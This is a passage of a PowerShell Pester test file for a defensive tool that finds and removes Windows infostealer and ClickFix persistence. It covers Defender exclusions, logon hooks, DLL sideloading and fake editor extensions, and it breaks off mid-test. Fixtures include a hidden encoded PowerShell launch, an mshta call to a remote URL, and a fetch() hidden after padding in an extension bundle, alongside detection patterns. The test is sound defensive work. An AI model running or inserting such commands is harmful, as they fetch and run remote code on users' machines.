        if (Test-Path -LiteralPath $script:SafeKey) { Remove-Item -LiteralPath $script:SafeKey -Recurse -Force }
    }

    It 'removes the stealer exclusions and the broad ones added with them' {
        Invoke-SettingsCheck (New-Preference -Path @('C:\ProgramData\Windows\Microsoft', 'C:\Users\a\Downloads', 'D:\Games\MyGame'))
        $script:Findings.Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Tier -ne 'Fix' -or $_.Action -ne 'RemoveExclusion' }).Count | Should -Be 0
    }

    It 'asks about broad exclusions and ignores a single program folder' {
        Invoke-SettingsCheck (New-Preference -Path @('C:\', 'C:\Users\a\AppData\Local\Temp\*', 'C:\Dev\project', 'C:\Program Files\MyApp') `
            -Process @('powershell.exe', 'C:\Dev\node.exe') -Extension @('.exe', 'log'))
        $script:Findings.Count | Should -Be 4
        @($script:Findings | Where-Object { $_.Tier -ne 'Review' }).Count | Should -Be 0
    }

    It 'ignores the placeholder Windows shows without administrator rights' {
        Invoke-SettingsCheck (New-Preference -Path @('N/A: Must be an administrator to view exclusions'))
        $script:Findings.Count | Should -Be 0
    }

    It 'removes an exclusion, checks the result and puts it back on restore' {
        $script:Calls = New-Object System.Collections.Generic.List[string]
        Mock Set-DefenderExclusion { $script:Calls.Add(('{0}|{1}|{2}' -f $Kind, $Value, [bool]$Remove)) }
        Mock Get-DefenderPreference { New-Preference -Path @('D:\Other') }
        Invoke-SettingsCheck (New-Preference -Path @('C:\ProgramData\Windows\Microsoft'))
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'removed'
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        $script:Calls | Should -Be @('Path|C:\ProgramData\Windows\Microsoft|True', 'Path|C:\ProgramData\Windows\Microsoft|False')
    }

    It 'says so when Defender still lists the exclusion' {
        Mock Set-DefenderExclusion { }
        Mock Get-DefenderPreference { New-Preference -Path @('C:\ProgramData\Windows\Microsoft') }
        Invoke-SettingsCheck (New-Preference -Path @('C:\ProgramData\Windows\Microsoft'))
        $result = Invoke-Finding $script:Findings[0]
        $result.Result | Should -Be 'failed'
        $result.Note | Should -Match 'still lists'
    }

    It 'restores cloud protection only when both settings are off' {
        $script:Cloud = @()
        Mock Set-DefenderCloud { $script:Cloud += ('{0},{1}' -f $Maps, $Samples) }
        Invoke-SettingsCheck (New-Preference -Maps 0 -Samples 1)
        $script:Findings.Count | Should -Be 0
        Invoke-SettingsCheck (New-Preference -Maps 0 -Samples 2)
        $script:Findings[0].Rule | Should -Be 'DEFENDER-CLOUD-OFF'
        $script:Findings[0].Tier | Should -Be 'Review'
        (Invoke-Finding $script:Findings[0]).Result | Should -Be 'enabled'
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        $script:Cloud | Should -Be @('2,1', '0,2')
    }

    It 'repairs SmartScreen and blocked Windows tools and restores them' {
        foreach ($name in @('Explorer', 'Policy', 'Tools')) { New-Item -Path "$($script:SafeKey)\$name" -Force | Out-Null }
        New-ItemProperty -LiteralPath "$($script:SafeKey)\Explorer" -Name 'SmartScreenEnabled' -Value 'Off' | Out-Null
        New-ItemProperty -LiteralPath "$($script:SafeKey)\Policy" -Name 'EnableSmartScreen' -Value 0 -PropertyType DWord | Out-Null
        New-ItemProperty -LiteralPath "$($script:SafeKey)\Tools" -Name 'DisableTaskMgr' -Value 1 -PropertyType DWord | Out-Null
        New-ItemProperty -LiteralPath "$($script:SafeKey)\Tools" -Name 'DisableRegistryTools' -Value 0 -PropertyType DWord | Out-Null

        Invoke-SettingsCheck
        @($script:Findings | ForEach-Object { $_.Rule } | Sort-Object) | Should -Be @('SMARTSCREEN-OFF', 'SMARTSCREEN-POLICY', 'TOOL-LOCKED')
        @($script:Findings | Where-Object { $_.Tier -ne 'Review' }).Count | Should -Be 0
        foreach ($finding in $script:Findings.ToArray()) { @('removed', 'repaired') | Should -Contain (Invoke-Finding $finding).Result }

        (Get-Item -LiteralPath "$($script:SafeKey)\Explorer").GetValue('SmartScreenEnabled') | Should -Be 'Warn'
        (Get-Item -LiteralPath "$($script:SafeKey)\Tools").GetValueNames() | Should -Be @('DisableRegistryTools')
        Write-Manifest
        Invoke-Restore -ManifestPath (Join-Path $script:QuarantineDir 'manifest.csv')
        (Get-Item -LiteralPath "$($script:SafeKey)\Explorer").GetValue('SmartScreenEnabled') | Should -Be 'Off'
        (Get-Item -LiteralPath "$($script:SafeKey)\Tools").GetValue('DisableTaskMgr') | Should -Be 1
    }
}

Describe 'Hidden logon hooks' {

    BeforeEach {
        $script:Findings = New-Object System.Collections.Generic.List[object]
        $script:Targets  = @{}
    }

    It 'rates a hook by what it starts' {
        (Get-LogonHookVerdict -Kind 'LogonScript' -Command 'powershell -w hidden -enc SQBFAFgA').Severity | Should -Be 'High'
        (Get-LogonHookVerdict -Kind 'LogonScript' -Command 'C:\Tools\drives.cmd').Severity | Should -Be 'Medium'
        Get-LogonHookVerdict -Kind 'LogonScript' -Command '' | Should -BeNullOrEmpty
    }

    It 'skips known shell add-ons but not a command chained behind them' {
        Get-LogonHookVerdict -Kind 'AutoRun' -Command '"C:\Program Files\clink\clink.bat" inject --autorun' | Should -BeNullOrEmpty
        Get-LogonHookVerdict -Kind 'AutoRun' -Command '@chcp 65001>nul' | Should -BeNullOrEmpty
        (Get-LogonHookVerdict -Kind 'AutoRun' -Command 'chcp 65001 & C:\Tools\x.exe').Severity | Should -Be 'Medium'
    }

    It 'skips Windows screen savers and reviews an unsigned one elsewhere' {
        Get-LogonHookVerdict -Kind 'ScreenSaver' -Command (Join-Path $env:SystemRoot 'System32\Bubbles.scr') | Should -BeNullOrEmpty
        $saver = Join-Path $TestDrive 'pretty.scr'
        Set-Content -LiteralPath $saver -Value 'x'
        (Get-LogonHookVerdict -Kind 'ScreenSaver' -Command $saver).Severity | Should -Be 'Medium'
    }

    It 'reads UTF-16 Group Policy script files and the scripts they start' {
        $policy = Join-Path $TestDrive ('policy-' + [guid]::NewGuid().ToString('N'))
        $scripts = Join-Path $policy 'User\Scripts'
        New-Item -ItemType Directory -Path (Join-Path $scripts 'Logon') -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $scripts 'scripts.ini') -Encoding Unicode -Value @(
            '[Logon]', '0CmdLine=bad.cmd', '0Parameters=', '1CmdLine=C:\Tools\drives.cmd', '1Parameters=/quiet',
            '[Logoff]', '0CmdLine=', '0Parameters='
        )
        Set-Content -LiteralPath (Join-Path $scripts 'Logon\bad.cmd') -Value 'mshta https://example.invalid/a'

        Test-LogonHooks -Hooks @() -PolicyRoot $policy

        $script:Findings.Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Rule -ne 'POLICY-SCRIPT' }).Count | Should -Be 0
        ($script:Findings | Where-Object { $_.Target -match 'Logon 0' }).Severity | Should -Be 'High'
        ($script:Findings | Where-Object { $_.Target -match 'Logon 1' }).Severity | Should -Be 'Medium'
        ($script:Findings | Where-Object { $_.Target -match 'Logon 1' }).Detail | Should -Match '/quiet'
        @($script:Findings | Where-Object { $_.Removable }).Count | Should -Be 2
    }

    It 'no longer skips batch files in the Startup folder' {
        $startup = Join-Path $TestDrive ('startup-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $startup -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $startup 'bad.cmd') -Value @('@echo off', 'powershell -w hidden -enc SQBFAFgA')
        Set-Content -LiteralPath (Join-Path $startup 'mine.bat') -Value 'net use Z: \\nas\files'

        Test-StartupFolders -Folders @($startup)

        $script:Findings.Count | Should -Be 2
        ($script:Findings | Where-Object { $_.Target -like '*bad.cmd' }).Severity | Should -Be 'High'
        ($script:Findings | Where-Object { $_.Target -like '*mine.bat' }).Severity | Should -Be 'Low'
        @($script:Findings | Where-Object { $_.Removable }).Count | Should -Be 2
    }

    It 'does not treat a copied article as a clipboard lure' {
        $article = @(1..14 | ForEach-Object { 'Paragraph about the campaign and wln.ink, number ' + $_ }) -join "`r`n"
        Test-ClipboardLure -Text $article
        $script:Findings.Count | Should -Be 0

        Test-ClipboardLure -Text ($article + "`r`npowershell -w hidden -enc SQBFAFgA")
        $script:Findings.Count | Should -Be 1
    }
}

Describe 'ClickFix sideload staging guard' {

    BeforeAll {
        function New-SideloadFolder {
            param(
                [string]$Folder,
                [object[]]$Executables = @(),
                [object[]]$Libraries = @()
            )
            return [pscustomobject]@{
                Folder      = $Folder
                Executables = $Executables
                Libraries   = $Libraries
            }
        }
    }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'flags a known Windows host beside an unsigned Windows-named DLL as a confirmed High finding' {
        $folder = Join-Path $TestDrive 'ProgramData\7168f7f870a45fbb'
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'LockScreenContentServer.exe'; Signed = $true
                OriginalFilename = 'LockScreenContentServer.exe'; Company = 'Microsoft Corporation'
            }
        ) -Libraries @(
            [pscustomobject]@{ Name = 'dui70.dll'; Signed = $false; SystemName = $true; Sha256 = '' }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Target | Should -Be $folder
        $script:Findings[0].Evidence | Should -Match 'known ClickFix-abused host'
        $script:Findings[0].Evidence | Should -Match 'LockScreenContentServer\.exe'
        $script:Findings[0].Evidence | Should -Match 'dui70\.dll'
        $script:Findings[0].Evidence | Should -Match 'Windows system DLL name'
        $script:Findings[0].Detail | Should -Not -Match 'Report-only'
    }

    It 'flags a signed host beside an unsigned Windows-named DLL in a random staging folder' {
        $folder = Join-Path $TestDrive '1796497580968'
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'LegitTool.exe'; Signed = $true
                OriginalFilename = 'LegitTool.exe'; Company = 'Example'
            }
        ) -Libraries @(
            [pscustomobject]@{ Name = 'mscoree.dll'; Signed = $false; SystemName = $true; Sha256 = '' }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Evidence | Should -Match 'signed EXE: LegitTool\.exe'
        $script:Findings[0].Evidence | Should -Match 'mscoree\.dll'
    }

    It 'flags a renamed signed host beside an unsigned non-system DLL in a random Temp folder' {
        $folder = Join-Path $TestDrive 'i43ywgRqjOLKBriR'
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'DisplayHelper.exe'; Signed = $true
                OriginalFilename = 'RealTool.exe'; Company = 'Contoso'
            }
        ) -Libraries @(
            [pscustomobject]@{ Name = 'vendor42.dll'; Signed = $false; SystemName = $false; Sha256 = '' }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Evidence | Should -Match 'renamed signed EXE'
        $script:Findings[0].Evidence | Should -Match 'RealTool\.exe'
        $script:Findings[0].Evidence | Should -Match 'vendor42\.dll'
    }

    It 'matches CertEnrollCtrl.exe by file name even though its original name is EnrollComServer.exe' {
        $folder = Join-Path $TestDrive ('stage-' + [guid]::NewGuid().ToString('N'))
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'CertEnrollCtrl.exe'; Signed = $true
                OriginalFilename = 'EnrollComServer.exe'; Company = 'Microsoft Corporation'
            }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Evidence | Should -Match 'known ClickFix-abused host'
        $script:Findings[0].Evidence | Should -Match 'CertEnrollCtrl\.exe'
    }

    It 'does not flag a third-party abused host by name unless it was renamed' {
        $folder = Join-Path $TestDrive ('stage-' + [guid]::NewGuid().ToString('N'))
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'topoedit.exe'; Signed = $true
                OriginalFilename = 'topoedit.exe'; Company = 'Microsoft Corporation'
            }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 0
    }

    It 'flags a known ClickFix-abused signed host even without a DLL' {
        $folder = Join-Path $TestDrive ('stage-' + [guid]::NewGuid().ToString('N'))
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'OptMatrix.exe'; Signed = $true
                OriginalFilename = 'topoedit.exe'; Company = 'Microsoft Corporation'
            }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Evidence | Should -Match 'known ClickFix-abused host'
        $script:Findings[0].Evidence | Should -Match 'topoedit\.exe'
    }

    It 'flags a known ClickFix sideload DLL hash on its own' {
        $folder = Join-Path $TestDrive ('stage-' + [guid]::NewGuid().ToString('N'))
        $known = '041111392197f7d3b868b2cc03da05ef2900d419e5684aa49b7e24a173d77956'
        $data = New-SideloadFolder -Folder $folder -Libraries @(
            [pscustomobject]@{ Name = 'tedutil.dll'; Signed = $false; SystemName = $false; Sha256 = $known }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Evidence | Should -Match 'known ClickFix sideload DLL hash'
        $script:Findings[0].Evidence | Should -Match 'tedutil\.dll'
    }

    It 'reviews an unsigned Windows-named DLL alone as Medium' {
        $folder = Join-Path $TestDrive ('stage-' + [guid]::NewGuid().ToString('N'))
        $data = New-SideloadFolder -Folder $folder -Libraries @(
            [pscustomobject]@{ Name = 'winmm.dll'; Signed = $false; SystemName = $true; Sha256 = '' }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Evidence | Should -Match 'winmm\.dll'
        $script:Findings[0].Detail | Should -Not -Match 'Report-only'
    }

    It 'excludes Update.exe from host matching' {
        $normal = Join-Path $TestDrive ('stage-' + [guid]::NewGuid().ToString('N'))
        $system = Join-Path $TestDrive ('stage-' + [guid]::NewGuid().ToString('N'))
        $data = @(
            (New-SideloadFolder -Folder $normal -Executables @(
                [pscustomobject]@{ Name = 'Update.exe'; Signed = $true; OriginalFilename = 'updater.exe'; Company = 'Squirrel' }
            ) -Libraries @(
                [pscustomobject]@{ Name = 'helper.dll'; Signed = $false; SystemName = $false; Sha256 = '' }
            )),
            (New-SideloadFolder -Folder $system -Executables @(
                [pscustomobject]@{ Name = 'Update.exe'; Signed = $true; OriginalFilename = 'Update.exe'; Company = 'Squirrel' }
            ) -Libraries @(
                [pscustomobject]@{ Name = 'winmm.dll'; Signed = $false; SystemName = $true; Sha256 = '' }
            ))
        )

        Test-SideloadStaging -FolderData $data -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        @($script:Findings | Where-Object { $_.Rule -eq 'SIDELOAD-STAGING' }).Count | Should -Be 0
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-REVIEW'
        $script:Findings[0].Target | Should -Be $system
        $script:Findings[0].Evidence | Should -Not -Match 'Update\.exe'
    }

    It 'leaves normal portable app pairs and signed DLLs alone' {
        $portable = Join-Path $TestDrive ('stage-' + [guid]::NewGuid().ToString('N'))
        $signedDll = Join-Path $TestDrive ('stage-' + [guid]::NewGuid().ToString('N'))
        $data = @(
            (New-SideloadFolder -Folder $portable -Executables @(
                [pscustomobject]@{ Name = 'PortableApp.exe'; Signed = $true; OriginalFilename = 'PortableApp.exe'; Company = 'Example' }
            ) -Libraries @(
                [pscustomobject]@{ Name = 'vendor.dll'; Signed = $false; SystemName = $false; Sha256 = '' }
            )),
            (New-SideloadFolder -Folder $signedDll -Executables @(
                [pscustomobject]@{ Name = 'PortableApp.exe'; Signed = $true; OriginalFilename = 'PortableApp.exe'; Company = 'Example' }
            ) -Libraries @(
                [pscustomobject]@{ Name = 'dui70.dll'; Signed = $true; SystemName = $true; Sha256 = '' }
            ))
        )

        Test-SideloadStaging -FolderData $data -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 0
    }

    It 'scans roots for an unsigned Windows-named DLL and ignores ordinary files' {
        $root = Join-Path $TestDrive ('sideload-root-' + [guid]::NewGuid().ToString('N'))
        $bad = Join-Path $root 'stage1'
        $good = Join-Path $root 'stage2'
        New-Item -ItemType Directory -Path $bad -Force | Out-Null
        New-Item -ItemType Directory -Path $good -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $bad 'winmm.dll') -Value 'MZ fake'
        Set-Content -LiteralPath (Join-Path $good 'notes.txt') -Value 'hello'
        Set-Content -LiteralPath (Join-Path $good 'vendor.dll') -Value 'MZ fake'

        Test-SideloadStaging -Roots @([pscustomobject]@{ Path = $root; Depth = 2 }) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $bad
        $script:Findings[0].Evidence | Should -Match 'winmm\.dll'
    }

    It 'reviews a sideload pair in a normal-named folder as Medium' {
        $folder = Join-Path $TestDrive 'MyPortableApp'
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'LegitTool.exe'; Signed = $true
                OriginalFilename = 'LegitTool.exe'; Company = 'Example'
            }
        ) -Libraries @(
            [pscustomobject]@{ Name = 'winmm.dll'; Signed = $false; SystemName = $true; Sha256 = '' }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'SIDELOAD-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Target | Should -Be $folder
        $script:Findings[0].Evidence | Should -Match 'signed EXE: LegitTool\.exe'
        $script:Findings[0].Evidence | Should -Match 'Windows system DLL name'
        $script:Findings[0].Detail | Should -Match 'portable app or game mod'
    }

    It 'leaves an Electron-style app bundle in a random folder alone' {
        $folder = Join-Path $TestDrive 'A1b2C3d4E5f6G7h8'
        New-Item -ItemType Directory -Path (Join-Path $folder 'locales') -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $folder 'resources.pak') -Value 'pak'
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'App.exe'; Signed = $true
                OriginalFilename = 'App.exe'; Company = 'Example'
            }
        ) -Libraries @(
            [pscustomobject]@{ Name = 'winmm.dll'; Signed = $false; SystemName = $true; Sha256 = '' },
            [pscustomobject]@{ Name = 'd3dcompiler_47.dll'; Signed = $false; SystemName = $true; Sha256 = '' }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 0
    }

    It 'leaves folders with many DLLs alone' {
        $folder = Join-Path $TestDrive 'B2c3D4e5F6g7H8i9'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        $libraries = @()
        for ($index = 1; $index -le 8; $index++) {
            $libraries += [pscustomobject]@{ Name = ('vendor{0}.dll' -f $index); Signed = $false; SystemName = $false; Sha256 = '' }
        }
        $libraries += [pscustomobject]@{ Name = 'winmm.dll'; Signed = $false; SystemName = $true; Sha256 = '' }
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'App.exe'; Signed = $true
                OriginalFilename = 'App.exe'; Company = 'Example'
            }
        ) -Libraries $libraries

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 0
    }

    It 'ignores common bundled runtime DLL names in the system-name check' {
        $folder = Join-Path $TestDrive 'Z9y8X7w6V5u4T3s2'
        $data = New-SideloadFolder -Folder $folder -Executables @(
            [pscustomobject]@{
                Name = 'App.exe'; Signed = $true
                OriginalFilename = 'App.exe'; Company = 'Example'
            }
        ) -Libraries @(
            [pscustomobject]@{ Name = 'd3dcompiler_47.dll'; Signed = $false; SystemName = $true; Sha256 = '' },
            [pscustomobject]@{ Name = 'vcruntime140.dll'; Signed = $false; SystemName = $true; Sha256 = '' }
        )

        Test-SideloadStaging -FolderData @($data) -RunValues @() -Tasks @()

        $script:Findings.Count | Should -Be 0
    }

    It 'recognises random staging folder names only' {
        Test-SideloadStagingName -Folder 'C:\ProgramData\f8f33b09aed97a47' | Should -BeTrue
        Test-SideloadStagingName -Folder 'C:\Users\Test\AppData\Local\Temp\1796497580968' | Should -BeTrue
        Test-SideloadStagingName -Folder 'C:\Users\Test\AppData\Local\Temp\i43ywgRqjOLKBriR' | Should -BeTrue
        Test-SideloadStagingName -Folder 'C:\ProgramData\DutekBot' | Should -BeTrue
        Test-SideloadStagingName -Folder 'C:\Users\Test\Downloads\MyPortableApp' | Should -BeFalse
        Test-SideloadStagingName -Folder 'C:\Users\Test\Downloads\stage1' | Should -BeFalse
    }

    It 'flags known persistence names and staging paths in Run values' {
        $runValues = @(
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'CertEnrollCtrl_Y0db6oZq9'; Value = 'C:\Users\Test\AppData\Local\Temp\CertEnrollCtrl.exe' },
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'Updater'; Value = 'C:\ProgramData\f8f33b09aed97a47\CertEnrollCtrl.exe' },
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'Stage'; Value = '%TEMP%\1796497580968\OptMatrix.exe' },
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'Helper'; Value = 'C:\Users\Test\AppData\Local\Temp\i43ywgRqjOLKBriR\vb7to8.exe' },
            [pscustomobject]@{ Key = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'; Name = 'Normal'; Value = 'C:\Program Files\App\app.exe' }
        )

        Test-SideloadStaging -FolderData @() -RunValues $runValues -Tasks @()

        $script:Findings.Count | Should -Be 4
        @($script:Findings | Where-Object { $_.Rule -ne 'SIDELOAD-RUN' }).Count | Should -Be 0
        @($script:Findings | Where-Object { $_.Removable }).Count | Should -Be 4
        @($script:Findings | Where-Object { $_.Severity -eq 'High' }).Count | Should -Be 4
        ($script:Findings | Where-Object { $_.Evidence -match 'persistence name' }).Target | Should -Match 'CertEnrollCtrl_Y0db6oZq9'
        ($script:Findings | Where-Object { $_.Evidence -match '16-character hex' }).Evidence | Should -Match 'Huntress'
        ($script:Findings | Where-Object { $_.Evidence -match '13-digit' }).Target | Should -Match 'Stage'
        ($script:Findings | Where-Object { $_.Evidence -match 'Elastic' }).Target | Should -Match 'Helper'
    }

    It 'flags scheduled tasks by known name or staging path with a removal action' {
        $tasks = @(
            [pscustomobject]@{
                TaskName = 'LockScreenContentServer_qQrRrJiHX'; TaskPath = '\'
                Actions = @([pscustomobject]@{ Execute = 'C:\Windows\System32\cmd.exe'; Arguments = '/c echo hi' })
            },
            [pscustomobject]@{
                TaskName = 'UpdaterCheck'; TaskPath = '\Vendor\'
                Actions = @([pscustomobject]@{ Execute = 'C:\ProgramData\DutekBot\SignExplorer32.exe'; Arguments = '' })
            },
            [pscustomobject]@{
                TaskName = 'DailyBackup'; TaskPath = '\'
                Actions = @([pscustomobject]@{ Execute = 'C:\Program Files\Backup\b.exe'; Arguments = '--run' })
            }
        )

        Test-SideloadStaging -FolderData @() -RunValues @() -Tasks $tasks

        $script:Findings.Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Rule -ne 'SIDELOAD-TASK' }).Count | Should -Be 0
        @($script:Findings | Where-Object { $_.Removable }).Count | Should -Be 2
        ($script:Findings | Where-Object { $_.Evidence -match 'task name' }).Target | Should -Be '\LockScreenContentServer_qQrRrJiHX'
        ($script:Findings | Where-Object { $_.Evidence -match 'DutekBot' }).Target | Should -Be '\Vendor\UpdaterCheck'
    }
}

Describe 'Editor extensions and Java sideload' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'flags a known fake AI extension folder as confirmed' {
        $root = Join-Path $TestDrive ('ext-root-' + [guid]::NewGuid().ToString('N'))
        $extension = Join-Path $root ($script:ExtensionBrands[0] + '.' + $script:ExtensionBrands[0] + '-1.0.24')
        New-Item -ItemType Directory -Path $extension -Force | Out-Null

        Test-EditorExtensions -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'EDITOR-EXTENSION'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $extension
        $script:Findings[0].Evidence | Should -Match 'brand folder'
        Test-Path -LiteralPath $extension | Should -BeTrue
    }

    It 'finds the dropper marker at the tail of a normal extension bundle' {
        $root = Join-Path $TestDrive ('ext-root-' + [guid]::NewGuid().ToString('N'))
        $folder = Join-Path $root 'random.extension-1.0.0\extension\dist'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        $bundle = Join-Path $folder 'extension.js'
        $filler = ('/*' + ('A' * 300000) + '*/')
        [IO.File]::WriteAllText($bundle, $filler + "`nfetch('https://example.invalid" + $script:ExtensionNeedles[0] + "')")

        Test-EditorExtensions -Roots @($root)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'EDITOR-EXTENSION'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Evidence | Should -Match ([regex]::Escape($script:ExtensionNeedles[0]))
    }

    It 'leaves clean extensions and missing roots alone' {
        $root = Join-Path $TestDrive ('ext-root-' + [guid]::NewGuid().ToString('N'))
        $folder = Join-Path $root 'other.extension-1.0.0\extension\dist'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $folder 'extension.js') -Value 'console.log("ok");'

        Test-EditorExtensions -Roots @($root, (Join-Path $TestDrive 'no-editor-here'))

        $script:Findings.Count | Should -Be 0
    }

    It 'flags an unsigned fake jli.dll in a temp staging folder' {
        $temp = Join-Path $TestDrive ('temp-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $temp 'wuauclt-b38806a7'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $jli = Join-Path $dir 'jli.dll'
        Set-Content -LiteralPath $jli -Value 'MZ fake loader'
        Set-Content -LiteralPath (Join-Path $dir 'javaw.exe') -Value 'signed stand-in'
        Set-Content -LiteralPath (Join-Path $dir 'vcruntime140.dll') -Value 'runtime'

        Test-JavaSideload -TempDir $temp

        $script:Findings.Count | Should -Be 2
        $removable = @($script:Findings | Where-Object { $_.Rule -eq 'JLI-SIDELOAD' })
        $removable.Count | Should -Be 1
        $removable[0].Severity | Should -Be 'High'
        $removable[0].Removable | Should -BeTrue
        $removable[0].Target | Should -Be $jli
        $removable[0].Sha256.Length | Should -Be 64
        $removable[0].Detail | Should -Match 'javaw\.exe'
        $context = @($script:Findings | Where-Object { $_.Rule -eq 'JLI-CONTEXT' })
        $context.Count | Should -Be 1
        $context[0].Tier | Should -Be 'Fix'
    }

    It 'leaves unrelated temp folders alone' {
        $temp = Join-Path $TestDrive ('temp-' + [guid]::NewGuid().ToString('N'))
        $java = Join-Path $temp 'my-java'
        $pattern = Join-Path $temp 'setup-abc123'
        New-Item -ItemType Directory -Path $java -Force | Out-Null
        New-Item -ItemType Directory -Path $pattern -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $java 'jli.dll') -Value 'MZ fake'
        Set-Content -LiteralPath (Join-Path $pattern 'notes.txt') -Value 'nothing here'

        Test-JavaSideload -TempDir $temp

        $script:Findings.Count | Should -Be 0
    }

    It 'flags a Java launcher running from a temp staging folder' {
        $fake = @(
            [pscustomobject]@{ ProcessName = 'javaw'; Id = 700; Path = 'C:\Users\Test\AppData\Local\Temp\runtime_d43f300e\javaw.exe' },
